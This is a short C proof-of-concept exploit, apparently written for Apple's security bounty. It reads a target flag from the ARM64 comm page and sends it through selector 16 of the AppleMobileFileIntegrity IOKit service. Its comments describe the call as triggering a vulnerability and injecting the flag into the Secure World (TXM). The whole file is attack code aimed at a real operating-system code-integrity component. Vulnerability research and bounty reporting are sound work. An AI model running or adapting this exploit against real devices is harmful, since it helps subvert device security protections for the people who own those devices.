#include <stdio.h>
#include <stdlib.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <stdint.h>

// Apple Security Bounty Target Flag Definitions (ARM64)
#define COMM_PAGE64_BASE_ADDRESS      (0x0000000FFFFFC000)
#define _COMM_PAGE_ASB_TARGET_KERN_VALUE    (COMM_PAGE64_BASE_ADDRESS+0x330)

int main() {
    // 1. Read the randomized Kernel Target Flag
    uint64_t target_val = *(uint64_t *)(_COMM_PAGE_ASB_TARGET_KERN_VALUE);
    uint32_t lower_32 = (uint32_t)(target_val & 0xFFFFFFFF);
    
    printf("[*] Apple Security Bounty Target Flag Capture\n");
    printf("[*] Target Flag (64-bit): 0x%llx\n", target_val);
    printf("[*] Target Flag (Lower 32 Decimal): %u\n", lower_32);
    printf("[!] Press ENTER to inject this flag into the Secure World (TXM)...");
    getchar();

    // 2. Connect to AppleMobileFileIntegrity
    io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AppleMobileFileIntegrity"));
    if (!service) { printf("[-] Service missing.\n"); return 1; }
    
    io_connect_t connect;
    IOServiceOpen(service, mach_task_self(), 0, &connect);
    
    // 3. Trigger the vulnerability (Selector 16)
    // We pass the Target Flag as the scalar argument.
    printf("[!] Sending payload...\n");
    IOConnectCallMethod(connect, 16, &target_val, 1, NULL, 0, NULL, NULL, NULL, NULL);
    
    return 0;
}
